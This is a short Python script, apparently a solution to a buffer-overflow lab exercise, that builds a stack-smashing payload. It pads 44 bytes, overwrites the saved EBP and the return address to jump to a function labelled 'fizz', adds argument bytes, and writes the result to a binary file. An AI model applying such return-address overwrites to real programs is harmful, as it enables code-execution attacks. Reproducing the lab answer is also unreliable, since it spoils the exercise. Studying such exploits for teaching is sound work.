payload = b"4" * 44
payload += b"\x20\x37\x68\x55"  # EBP
payload += b"\x58\xfa\x83\x80"  # fizz
payload += b"\x01\x00\x00\x00"  # 1 argc
payload += b"\x12\xe2\x48\x15"  # ARG1


with open("buffer_fizz.bin", "wb") as f:
    f.write(payload)